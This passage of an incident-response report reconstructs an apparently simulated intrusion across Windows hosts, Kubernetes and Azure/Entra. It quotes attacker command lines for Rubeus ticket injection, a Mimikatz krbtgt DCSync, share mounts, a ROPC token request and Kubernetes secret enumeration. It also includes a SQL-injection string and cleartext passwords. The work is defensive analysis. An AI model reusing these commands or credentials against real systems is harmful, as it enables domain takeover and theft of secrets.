**Assessment:** Host logs corroborate the ELK findings and add the **definitive ESC1 evidence** (template flags + the four `Certify.exe` issuance events with serials and subjects); the **only triage blind spot is dc01's missing `.evtx`**, which is compensated by agent-forwarded telemetry. **Confidence: High.**

---

## F19. No on-host persistence; no attacker listener — "smash-and-grab" via cloud re-entry

**Evidence:** `evidence/windows_registry_persistence.txt`, `evidence/windows_kape_results.txt`, `evidence/windows_amcache.txt`, netstat/DNS summary.

- **Services:** across all 11 hosts, **no service** with a non-default binary path (`C:\Temp`, `C:\inetpub`, `ProgramData`, `Users`) was found (251 services on dc01 alone, all standard).
- **Scheduled tasks:** the only non-Microsoft tasks are the legitimate `\MizanChain\*` app tasks (Agent Folder Lock / Daily Shadow Copy) and the reviewed `\Microsoft\Windows\License Manager\TempSignedLicenseExchange` (created at provisioning, 2026-12-04T23:28) — **no attacker task**.
- **Registry Run keys / NTUSER.DAT:** no attacker `Run`/`RunOnce` value referencing `C:\Temp`, the web-shell dir, or the tooling; no attacker `BAM`/`MuiCache` beyond execution evidence (F15).
- **Network:** `netstat` on every host shows only standard listeners (`lsass` 88/389/636/3268/3269, `certsrv` 49784, etc.) — **no attacker C2 listener / backdoor port**. `DNSCache` contains no `artex.agenticir.si` resolution (the C2 was reached through the egress proxy — F6/egress01 — so hosts never resolved it directly); the only external name cached is the benign IR endpoint `es.agentic-ir.com` (191.215.36.104).

**Assessment:** The operator deliberately avoided durable on-host persistence and instead **re-entered the fleet through Azure Run Command** (F5/F12) and the compromised service principal — meaning **remediation cannot rely on host IOC sweeps alone**; the Azure/Entra identities and the Run Command channel must be revoked. **Confidence: High.**

---

## F20. ca01 host logs capture the exact Kerberos-abuse chain (Rubeus → `mk.exe` DCSync `krbtgt` → share mounting)

**Evidence:** `evidence/ca01_host_process_events.txt` (EID `4688` process-creation from `Mizan-ca01-kape-20261207/uploads/.../Security.evtx`, extracted with `/tmp/opencode/evtx_extract.py`), `evidence/ca01_cert_events.txt` (F18), `evidence/prefetch_tools.txt` (ca01 `RUBEUS` 21:10).

The ca01 Security channel records the **actual command lines** the actor ran as `MIZAN\SYSTEM` after obtaining the ESC1 certificate — the on-host counterpart of the DCSync seen in ELK (`evidence/security_4662_replication.jsonl`):

- **21:09:08** — `powershell -NoProfile -ExecutionPolicy Bypass -File C:\Temp\job.ps1` (the RunCommand two-stage loader, F12).
- **21:09:10** — `C:\Temp\Rubeus.exe ptt /ticket:C:\Temp\adm.kirbi` — **inject the ESC1-forged PKINIT ticket** into the session.
- **21:09:11** — `C:\Temp\mk.exe privilege::debug "lsadump::dcsync /domain:corp.mizanchain.com /dc:dc01.corp.mizanchain.com /user:krbtgt /authticket:C:\Temp\adm.kirbi" exit` — **DCSync of the `krbtgt` account using the forged ticket** (Mimikatz variant; matches the dc01 `HackTool:Win32/Mimikatz!pz` classification in F17 and the ELK `4662` replication events). This is the step that yields **domain-wide Golden-Ticket capability**.
- **21:09:53 / 21:10:27** — `Rubeus asktgs /service:cifs/dc01.corp.mizanchain.com /dc:10.10.1.10 /enctype:aes256 /ptt` (twice, once with `/ticket:C:\Temp\adm.kirbi`) — request/inject a CIFS service ticket to reach dc01.
- **23:09:36 → 23:10:51** — four `net.exe use` invocations mounting **`\\dc01\SYSVOL`** and **`\\10.10.1.15\Treasury`** with the **cleartext `svc_settle` credential** (`/user:corp.mizanchain.com\svc_settle o3WJkSxBUQ1O6GA1G2HRBO7SAa1!`), mapping drives `Z:` and `Y:` — the credential-reuse step that reaches the settlement share (F16).

Supporting ca01 events: `4648` explicit-credential logons by `mzcadmin` (LogonType 8, `4627`) at 2026-12-05 13:06 from the provisioning `Script_mzc-ad-adcs_0.ps1`; `4886/4887` cert issuance and `5058/5059/5061` CA crypto operations (F18).

**Assessment:** The host logs convert the "DCSync" inference into **verbatim attacker commands**, confirming (a) ESC1 certificate → PKINIT → `krbtgt` DCSync (Golden-Ticket material), and (b) reuse of the cleartext `svc_settle` password to mount the treasury/SYSVOL shares. **Confidence: High.**

---

## F21. fs01 Sysmon captures the cloud-admin ROPC theft, a k8s API pivot, and the share sweep (on-host)

**Evidence:** `evidence/fs01_sysmon_attacker_commands.txt` (Sysmon EID `1` process-create / EID `11` file-create from `Mizan-fs01-kape-20261207/uploads/.../Microsoft-Windows-Sysmon%4Operational.evtx`).

fs01's Sysmon operational log records, as `NT AUTHORITY\SYSTEM`, the **actual command lines** behind the RunCommand payloads (F12) — corroborating and dating them on-host:

- **2026-12-06T23:57:58 — cloud-admin ROPC credential theft.** `curl.exe -s -m 25 -o C:\Temp\i267\ropc.json -w %{http_code} -X POST -d client_id=04b07795-8ddb-461a-bbee-02f9e1bf7b46&scope=https://graph.microsoft.com/.default&grant_type=password&username=cloudadmin@mizanchain.onmicrosoft.com&password=Welcome1! https://login.microsoftonline.com/074e3f93-4944-43f3-9f8d-6847e6bd7e04/oauth2/v2.0/token`. The actor performed a **Resource-Owner-Password-Credentials grant against Entra ID (tenant `074e3f93-…`)** using the **`cloudadmin` global-admin password in cleartext**, writing the resulting token to `ropc.json`. This is the cloud identity behind the M365/Graph access (F9/F12) — and it explains the `cloudadmin` sign-ins noted in the Entra logs.
- **2026-12-06T23:50–23:53 — Kubernetes API access from fs01.** `certutil.exe -MergePFX C:\Temp\i267\cl.crt C:\Temp\i267\cl.key C:\Temp\i267\cl.pfx` (23:51:51) builds a client certificate, then `curl.exe --cert C:\Temp\i267\cl.pfx:x -k … https://k8s.corp.mizanchain.com:6443/version`, `/apis/authentication.k8s.io/v1/selfsubjectreviews`, and **`/api/v1/namespaces/kyc/secrets`** (23:50–23:53). The k8s cluster pivot is therefore **not limited to lnx01** — the actor also reached the API server from **fs01** using a certificate client, enumerating the **`kyc` namespace secrets**.
- **2026-12-06T23:43 — share sweep.** A run of `net.exe use \\10.10.1.15\{Finance,HR,IT,Projects}` (and drive-mapped variants `1:–4:`) with the **cleartext `svc_settle` credential** (`/user:corp.mizanchain.com\svc_settle o3WJkSxBUQ1O6GA1G2HRBO7SAa1!`) — mounting every corporate file share on fs01.
- **2026-12-06T23:55 — loot staging** (Sysmon EID `11`): `C:\Temp\i267\loot\{18__Finance__DecemberClose-2026__README-December-Workset.md, 80__IT__Runbooks__k8s__README.md, fy2025.zip, hr_oct.zip}` — the Finance/IT document haul staged under `i267` (F16).

> **Correction (Azure pass).** The ROPC grant above was **attempted but failed**: the Entra sign-in logs show the `cloudadmin@mizanchain.onmicrosoft.com` password-grant attempts all returned **`50126` (invalid credentials)** — including the fs01 attempts from `135.116.68.125` at 23:56–23:57Z and the 22:33Z attempts from `37.27.52.19` (see `evidence/azure_entra_signins.txt`, `signIns-interactiveUser.jsonl`). So `Welcome1!` was **not** the valid `cloudadmin` password, and the actor did **not** obtain a `cloudadmin` Graph token this way; the cloud identity actually used for the Entra escalation was the compromised **`adm.r.cruz`** (F25). The command line is still strong on-host evidence of *intent* (cleartext cloud-admin password in a curl ROPC), but the credential theft is **CONTRADICTED** by the cloud sign-in logs. `cloudadmin` RunCommand provisioning activity (F24) is legitimate and unrelated to this ROPC.

**Assessment:** The fs01 endpoint log converts the reconstructed RunCommand playbook into **verbatim, timestamped execution**: a (failed) `cloudadmin` Entra ROPC attempt, a second Kubernetes API pivot path (fs01, client-cert, `kyc` secrets), and the `svc_settle` share sweep. **Confidence: High** (for the command lines); the ROPC *credential validity* is **CONTRADICTED** by the Entra sign-in logs.

---

## F22. Supply-chain **container-registry image poisoning** (Kubernetes) — tampered `settlement-engine:1.4.0`

**Evidence:** `evidence/lnx01_attacker_workspace.txt` (registry manifest-diff history + the operator's registry API commands), `evidence/lnx01_c2_download_and_stragglers.txt` (`img/app/settle.py` original vs `hj/app/settle.py` rogue), `evidence/k8s_egress_triage.txt` (k8s02 `settlement-engine` pod logs), `evidence/lnx01_scripts.txt`.

From lnx01 the actor reached the **internal container registry** `registry.corp.mizanchain.com:30500` (= `10.10.3.11:30500`, a NodePort on k8s02) — anonymously (`GET /v2/_catalog`) — and **pushed a tampered manifest over the production payments image**:

- **Image:** `registry.corp.mizanchain.com:30500/mizan/settlement-engine:1.4.0` (the legitimate settlement CronJob, `org.opencontainers.image.vendor: Mizan Chain`).
- **Manifest history (from the pulled image config):** the original image was built 2026-12-05 06:53; the actor appended layers via `PUT /v2/mizan/settlement-engine/manifests/1.4.0` at **2026-12-06T23:34:00Z** (`COPY app/settle.py # hijack layer (pentest)`), **23:36:00Z** (`hijack layer 2 (pentest, 0755/0644)`), and **23:38:00Z** (`hijack v2 (marker+keys, 0644)`), changing the top layer `diff_id` each time.
- **Payload:** the injected `/app/settle.py` is `hj/app/settle.py` — `print("HIJACK-MARKER-v2")`, then **base64-dumps every file under `/keys/*`** (the mounted `settlement-bank` secret: `bank_sftp_ed25519`, `payment_signing.pem`), the **full process environment**, and the **Kubernetes service-account token**. It replaces the legitimate `img/app/settle.py` (which wrote settlement batches to `\\fs01\Treasury\Settlements` as `svc_settle`).
- **Verification:** the actor created a probe pod `pentest-hijack-check` in `payments` (`image: registry.corp.mizanchain.com:30500/mizan/settlement-engine:1.4.0`, `imagePullPolicy: Always`, `settlement-bank` secret mounted read-only at `/keys`) to confirm the poisoned image executed; k8s02 `settlement-engine` pod logs then show **`HIJACK-MARKER-v2` re-executed hourly** (12-07 04:15/05:15/06:15) with `KEY bank_sftp_ed25519`/`payment_signing.pem`, `ENV`, and `TOKEN`.

**Assessment:** Beyond data theft, the actor achieved **code-execution persistence inside the Kubernetes payments platform** by poisoning a production image — any pod that pulls `settlement-engine:1.4.0` will exfiltrate the settlement signing keys, bank SFTP key, and its SA token, and will keep doing so on every schedule. This is **implanting an internal image (T1525 / T1195.002)**, and it is a *far more durable* foothold than anything on the Windows side (which had no persistence, F19) — it must be remediated by re-tagging/rebuilding the image from source and rotating the `settlement-bank` key material and the `deployer` SA token. **Confidence: High.**

---

# Azure Logs — cloud-side investigation (new authorization)

> The three findings below (F23–F28) extend the investigation into the newly-authorized **`Azure Logs/`** corpus (Sentinel `law-mizan-soc`, the earlier `law-agenticir-mizan-tenant` workspace, Defender XDR advanced hunting, Entra ID audit/sign-in, Microsoft 365, Azure Activity Log, ARM state snapshot and archived diagnostic blobs). Read-only; derived evidence in `investigation/evidence/azure_*.txt`. ATT&CK for the cloud stages is in F28.

## F23. WAF/upload edge evidence of the initial-access chain (Objective 4)

**Evidence:** `Azure Logs/law-mizan-soc/AGWFirewallLogs.jsonl` (112,380 rows; lines **1136/1145/1147** = the SQLi payloads), `Azure Logs/law-mizan-soc/MizanUpload_CL.jsonl` (179 rows; lines **143–179** = the tool uploads), `evidence/azure_uploads.txt`.

- Application Gateway WAF (`OperationName=ApplicationGatewayFirewall`) recorded **112,380 rule events, of which 112,185 came from `37.27.52.19`** — the C2 is the *only* source of WAF-signature traffic in the collection. Action split: **`Matched` 109,173 / `Detected` 3,012** (WAF running in **Detection** mode, not Prevention — which is why the exploit succeeded). Peak load ≈ **44,000 events/minute at 19:00Z**.
- Fired rule files (`FileDetails`) include **`SQLI.conf`, `RCE.conf`, `PROTOCOL-ENFORCEMENT.conf`**. Top request URIs: `/admin/Default.aspx` (63,501), `/Track.aspx` (42,263), then the web shells `/uploads/kyc/CUS-777777/{f,g,sh,put,s,e}.ASHX`.
- **SQL injection** (`AGWFirewallLogs` lines 1136/1145/1147, `19:02:59–19:03:19Z`): `… ; UPDATE admin_users SET role='admin' WHERE username='support' ; …` — a stacked-query SQLi that promoted a portal account, used to reach the upload surface.
- **Upload decision log** (`MizanUpload_CL`, app log on web01; `evidence/azure_uploads.txt`): each KYC upload's **SHA-256 + accept/reject**. The extension filter was defeated two ways: **casing** (`qa-probe.aspx` rejected → `qa-probe.ASPX`/`.Aspx` accepted; lines 143–179) and **`.jpg`-wrapping of executables** (`mk.jpg` and `mk.exe` share `sha256 61c0810a23580cf492a6ba4f7654566108331e7a4134c968c2d6a05261b2d8a1`; `pp.jpg`/`pp.exe` share `441cb057…`). Uploaded/hosted artefacts: shells `x/y/r/g/s/e/sh/put/srv/srv2/f.ASHX` and tools `mk.exe`, `pp.exe`, `gp.exe`, `sp.exe`, `jp.exe`. Early lab QA probes (`qa-probe.aspx` from `10.10.1.30` = lnx01 at 03:40) confirm the filter bypass was *deliberately* built into the lab app.

**Assessment:** The Azure edge logs independently reproduce the ELK initial-access chain (F1): the C2 drove 112k WAF hits, SQL-injected the portal to self-elevate, and smuggled tooling past a case-sensitivity + double-extension filter bypass. **Confidence: High.**

## F24. Azure control-plane validation of Run Command abuse (Objective 7)

**Evidence:** `Azure Logs/activity-log/mizan-{production,security}-2026-12-0X.json`, `Azure Logs/law-mizan-soc/AzureActivity.jsonl`, `evidence/azure_runcommand.txt`, `Azure Logs/azure-state/mizan-{security,production}/vm-run-commands.json` (empty).

Two independent control-plane sources corroborate F5 and add the caller-IP and cleanup detail:

| Source | RunCommand-family records | `runCommand/action` rows | Attribution |
|---|---|---|---|
| Sentinel `AzureActivity.jsonl` (6 Dec 02:00–7 Dec 08:00) | 3,229 | **3,125** | 1,652 by SP `782c556c` (`appId 91327cda`), 1,577 by `cloudadmin` |
| `activity-log/*.json` (3–7 Dec, production+security) | 4,505 | 3,977 (action) + 261 delete + 259 write + 8 read | 1,652 by SP `782c556c`, 2,853 by `cloudadmin` |

- **Caller IPs (Sentinel `AzureActivity.CallerIpAddress`): `37.27.52.19` = 1,633 (C2), `5.30.164.213` = 1,583 (legitimate cloudadmin provisioning), `135.116.68.125` = 13.**
- **Attack-window (`≥18:46Z`) = 1,644 `runCommand/action` (+ 2 `runCommand/write` = 1,646 runCommand-family), ALL by the `MizanPay-Deploy` SP — caller IPs `37.27.52.19` (1,631) and `135.116.68.125` (13)** (`evidence/azure_runcommand.txt`); first attacker RunCommand **19:43:33Z on web01** — immediately after the `findstr`-recovered SP secret (19:40:30) and the IMDS token theft. Targets: **fs01 534, web01 475, dc01 209/215, ws02 143, …**
- **Cleanup evidence:** 51 `…/runcommands/{DELETE}` operations (Sentinel) and the collected ARM snapshot `azure-state/vm-run-commands.json` is **empty for every VM** — i.e. the actor extended/deleted the RunCommand extensions after use, so the *live* resource state no longer shows the abuse; only the Activity Log retains it.

**Assessment:** Confirms and *reconciles* F5: the attacker's fleet-wide SYSTEM execution was issued entirely by the compromised `MizanPay-Deploy` service principal from the C2 IP, and the actor cleaned up the RunCommand extension state afterwards. **Confidence: High.**

## F25. Entra ID — recon, credential spray/lockout, permanent GA grants, and a second backdoored app (Objective 9)

**Evidence:** `Azure Logs/entra-mizan/directoryAudits.jsonl` (lines **392/418/765** = GA-outside-PIM; **511–513** = `pentest-i200-test` creation; **388–390/397** = SIM-Vendor secret updates), `entra-mizan/signIns-*.jsonl`, `entra-mizan-state/{users,applications,servicePrincipals,roleAssignments,conditionalAccessPolicies}.jsonl`, `defender-xdr/hunting/{GraphAPIAuditEvents,EntraIdSignInEvents}.jsonl`, `m365-ual/ual.jsonl`, `evidence/azure_entra_audits.txt`, `evidence/azure_entra_recon.txt`.

- **Graph-API recon from the C2** (`GraphAPIAuditEvents`, `IpAddress=37.27.52.19`): from **20:55–21:00Z** the actor enumerated `applications`, `servicePrincipals`, `directoryRoles` + role **members** (`/directoryRoles/{id}/members`), `roleManagement/directory/estimateAccess`, `appRoleAssignedTo` and `oauth2PermissionGrants` across **every** tenant app (4,377 `GET /servicePrincipals`) — hunting for over-privileged apps/app roles. Early calls return **403**, becoming **200** once `adm.r.cruz` was escalated. (`evidence/azure_entra_recon.txt`.)
- **Credential spray + lockout** (`EntraIdSignInEvents`, User-Agent **`curl/7.88.1`** then **`Python-urllib/3.12`** from `37.27.52.19`, lines **10411/10415**): `e.costa@mizanchain.com` produced **99 failed sign-ins (error 50053 = account locked)** plus 21×`50126`, then the actor targeted `adm.r.cruz`, `cloudadmin`, `helpdesk.temp`, `r.cruz`, `j.doe`, `n.tanaka`, `h.larsen`. **`helpdesk.temp` succeeded (error 0) from `37.27.52.19`** — its plaintext AD-`Description` password (F11#1) gave the actor its first Entra foothold.
- **Attacker-created Entra application:** at **20:59:48Z** `helpdesk.temp` `POST /applications` → **`pentest-i200-test`** (appId `89be0609-5f55-4950-8fd2-46cb9f2497e7`, object id `059645f4-…`), then added a password credential (`addPass` 200, **20:59:57**) and created its service principal (`20:59:58`). This is a **persistent credential-bearing backdoor app** (survives the window).
- **Permanent Global Administrator grants (outside PIM):** directoryAudits lines 392/418/765 record `Add member to role outside of PIM` → **Global Administrator** (`roleDefinitionId 62e90394-…`) for **`Helpdesk Temp` (`79c28bdb`)** and **`Renzon Cruz (admin)` (`281e5e83`)** at **23:01:36** and **23:22:58**, performed by `adm.r.cruz`. Final `roleAssignments.jsonl` confirms exactly three GA holders: `281e5e83` (adm.r.cruz), `79c28bdb` (helpdesk.temp) and `8a045aed` (Emergency Admin, pre-existing).
- **Second backdoored application:** `adm.r.cruz` (ip `135.116.68.125`) executed `Update application – Certificates and secrets management` on **`SIM-Vendor Cloud Backup Connector (simulated)`** (`appId a79f1031`, `id 5e40f32a`) at **23:22:02** and **23:24:43** — `POST /applications/5e40f32a…/addPass` (**403 before escalation → 200 after**, `GraphAPIAuditEvents`). The vendor backup connector — which holds the mailbox/backup scope — now carries an attacker credential.
- **Posture weakness (relevant to detection, not attack):** Conditional Access `Mizan - adm.r.cruz MFA except from lab office IP` is enabled — a lab-configured MFA exclusion for the very identity the actor abused.

**Assessment:** Extends F7 with the full Entra mechanics: C2-driven Graph recon, a password-spray that locked `e.costa`, entry via `helpdesk.temp`'s plaintext password, a **persistent backdoor app** (`pentest-i200-test`), **two permanent GA grants outside PIM**, and a **second backdoored app** (`SIM-Vendor`). **Confidence: High.**

## F26. Key Vault, Azure Storage and Microsoft 365 — secret access and data egress (Objective 10)

**Evidence:** `Azure Logs/law-mizan-soc/AzureDiagnostics.jsonl` (Category=AuditEvent, 287 rows; lines **127303–127305**, **97803/97834/98868** = secret reads), `law-mizan-soc/StorageBlobLogs.jsonl` (**lines 159257–159262** = the six backup-blob GETs), `law-mizan-soc/OfficeActivity.jsonl`, `m365-ual/ual.jsonl`, `m365-exchange/{mailboxes,message-trace}.json`, `evidence/azure_keyvault.txt`, `evidence/azure_storage_backups.txt`, `evidence/azure_m365.txt`.

- **Key Vault (`AzureDiagnostics`, Category `AuditEvent`; vaults `kv-mizanpay-app`, `kv-mzc-ops-8dd530`):** operations `SecretGet` 94, `SecretList` 66, `SecretSet` 13, `VaultPut` 1. Attacker reads include **`mizanpay-deploy-client`** (the deploy SP's client secret, line 97803), **`mizanpay-backups-sas`** (the storage SAS, line 97834) and **`app-mizanpay-db`** (the payments DB connection string, lines 127303–127305, `19:39:46Z` from `135.116.68.125` by appid `679f75ab` = web01 managed identity). **The attacker read the very secrets that authorized the RunCommand and backup-storage stages.**
- **Azure Storage — the six backup files downloaded:** account **`stmizanbackups`**, container `nightly/`, logs from a trusted/CLI path (`10.0.174.99`, `5.30.164.213`) created the container and listed blobs **15:44–15:52Z**, then at **20:00:46–20:00:48Z the C2 (`37.27.52.19`) `GetBlob`'d exactly six blobs** via the **SAS** (`sp=rwlac`, `AuthenticationType=SAS`) — sizes **2493, 726, 100832, 25923, 108825, 17269** bytes (`StorageBlobLogs` lines **159257–159262**). The `mizanpay-backups-sas` secret (above) is what the actor used; one earlier SA-key listing (`15:51:21`, `5.30.164.213`) is the lab placing the blobs.
- **Microsoft 365:** `OfficeActivity` (32 rows) + Purview UAL (925 rows) + `CloudAppEvents` (109 attack-window rows) show the tenant-side IAM/M365 echoes of the Entra actions (app/secret updates, `Set-Mailbox`, `Set-ConditionalAccessPolicy`, `O365SyncAdminUserPromotion`) attributed to **Cloud Admin (IT), Helpdesk Temp, Renzon Cruz (admin) and `SIM-Vendor Cloud Backup Connector`** — but **no mailbox-based exfiltration**.
- **Negative (important):** **no mail-forwarding and no inbox rule** is present — every one of the 19 mailboxes has `ForwardingSmtpAddress = null`, and the message-trace contains only Microsoft service/notification mail (PIM digests, Teams dial-in, trial notices). Email-attachment/URL telemetry refers only to Microsoft notifications.

**Assessment:** The cloud data-theft is confirmed and *chained*: the actor read the deploy-client secret, the backup **SAS** and the payments-DB string from Key Vault, then used the SAS to pull **exactly six backup blobs** from `stmizanbackups`. Microsoft 365 was *not* used as an exfiltration channel (no forwarding/rule) — an explicit **negative** finding. **Confidence: High.**

## F27. Defender XDR corroboration and cloud detection posture (Objectives 3, 8)

**Evidence:** `Azure Logs/defender-xdr/hunting/{DeviceNetworkEvents,DeviceLogonEvents,IdentityQueryEvents,DeviceFileEvents,DeviceRegistryEvents,CloudAppEvents,GraphAPIAuditEvents}.jsonl` (28 tables total; `Evidence/azure_defender_xdr.txt`, `evidence/azure_uploads_tools_dfe.txt`).

- **C2 network egress (DeviceNetworkEvents, lines 25897+):** `lnx01`→`37.27.52.19` (ports 8899/80/443/8080, `curl`) at 19:52–20:03; **`web01`→`artex.agenticir.si` (`37.27.52.19:443/80`, `curl.exe`) at 20:11 and 20:29**; `k8s02`→C2 (`python3.12`) 19:57. Later `191.215.36.104`/`es.agentic-ir.com` hits from `elastic-otel-collector.exe` (02:11–03:20) are the **benign IR/Elastic collector**.
- **Lateral movement (DeviceLogonEvents):** `svc_settle` and `adm.r.cruz` Network/Batch logons to **dc01, fs01, ca01, web01** (e.g. `svc_settle@corp` from `10.10.1.20` to dc01/fs01 at 19:39:35), plus `adm.r.cruz` **RemoteInteractive** into web01 (19:29) and fs01 (20:39) — corroborating F4/F6.
- **Directory recon (IdentityQueryEvents):** `svc_settle` and `adm.r.cruz` ran **LDAP `AllObjects/AllComputers/AllAccounts/AllGroups/AllUsers`** queries against **dc01** (19:23–20:44) — the Defender-side view of the F12 `script29/30` directory dump.
- **Tooling & uploads (DeviceFileEvents, `evidence/azure_uploads_tools_dfe.txt`):** the web-shell file writes into `C:\inetpub\mizanpay\uploads\kyc\CUS-777777\` (x/y/r/g/s/e/sh/put/f.ASHX; `ps/mk/gp/sp/jp.exe`) and the `C:\Users\adm.r.cruz\AppData\Local\Temp\__PSScriptPolicyTest_*` PowerShell execution markers on web01 (19:07/19:37).
- **Registry (DeviceRegistryEvents):** attack-window registry writes are **services/`ntoskrnl`/`networkwatcheragent` noise only** — no attacker Run-key/IFEO/service persistence, corroborating the no-persistence conclusion (F19) from the cloud side.
- **Detection posture:** consistent with F9/F13 — the cloud/Defender tables contain **detections without blocks**; the attacker achieved GA, app backdoors and 1,646 RunCommands.

**Assessment:** Defender XDR independently corroborates the C2 egress, the credential-based lateral movement, the LDAP directory dump and the on-disk webshell/tooling — i.e. the *same* campaign seen by ELK, now with cloud-source provenance, and with the same "detected, not blocked" posture. **Confidence: High.**

## F28. Cloud scope, impact, ATT&CK, and notable negatives

**Evidence:** this section and F23–F27; `Azure Logs/azure-state/` (ARM snapshot), `Azure Logs/SHA256SUMS`, `Azure Logs/README.md`.

**Cloud scope (confirmed acted-on):**
- **Azure control plane:** subscription `8dd530e7-ea00-47a8-914d-97e55b939292`; the **`MizanPay-Deploy`** SP (VM Contributor) abused for 1,646 fleet-wide RunCommands (F24).
- **Entra ID tenant** `074e3f93-4944-43f3-9f8d-6847e6bd7e04`: two permanent **Global Administrator** grants outside PIM (`adm.r.cruz`, `helpdesk.temp`), backdoor app **`pentest-i200-test`** (appId `89be0609…`, credential-bearing), backdoored vendor app **`SIM-Vendor Cloud Backup Connector`** (`a79f1031…`), and a **locked-out** user `e.costa` (F25).
- **Azure Key Vault / Storage / M365:** deploy-client secret, backup SAS and payments-DB string read; **six backup blobs pulled** via SAS from `stmizanbackups` (F26).
- **Kubernetes (cloud-adjacent):** payment secrets + poisoned production image (F3/F22).

**ATT&CK (cloud; new rows for `attack_mapping.md`):** T1078.004 (cloud accounts — `helpdesk.temp`/`adm.r.cruz`), T1110.003/.004 (password spray → lockout), T1087.004 (cloud/directory account discovery — Graph + LDAP), T1526 (cloud service discovery), T1098.001 (additional cloud credentials — Key Vault secret read), T1098.003 (additional cloud roles — GA outside PIM), T1136.003 (create cloud account — `pentest-i200-test` app/SP), T1552.004/T1552.001 (private keys / credentials from cloud secrets), T1530 (data from cloud storage — backup blobs), T1651 (cloud administration command — RunCommand), T1190 (public-facing app exploit — SQLi/upload), T1505.003 (web shell), T1567.002 (exfil to cloud storage — the SAS pull). Full table rows in `attack_mapping.md`.

**Notable negatives (evidence of absence within scope):**
- **No M365 data exfiltration** — no mail forwarding/inbox rule (F26); email telemetry is Microsoft service mail only.
- **No attacker on-host persistence** in the cloud-derived registry telemetry (F27) — matches F19 (the only durable foothold is the k8s image, F22).
- **Detection output deliberately absent from this release:** `SecurityAlert`/`SecurityIncident` (Sentinel) and `AlertInfo`/`AlertEvidence` (Defender XDR) are **not** in this release (README §"Not included in this release") — Objective 3 cloud alerting is reconstructed from ELK's 965 alerts + MDE detections (F9/F13/F27). Recorded as a gap, not a null result.
- **Raw VNet flow-log blobs** were not collected (only `NTA*` Traffic Analytics). Validation used the ten objectives and the `Azure Logs/README.md` claims; no external account of the incident was treated as evidence, and the evidence supports all of those claims.

**Assessment:** The cloud half of the incident is fully consistent with — and materially extends — the on-prem narrative: initial access at the edge (F23), management-plane execution (F24), tenant-wide identity compromise with persistence (F25), and secret/data theft (F26), with the same "detected, not blocked" posture and no M365 exfiltration. **Confidence: High.**
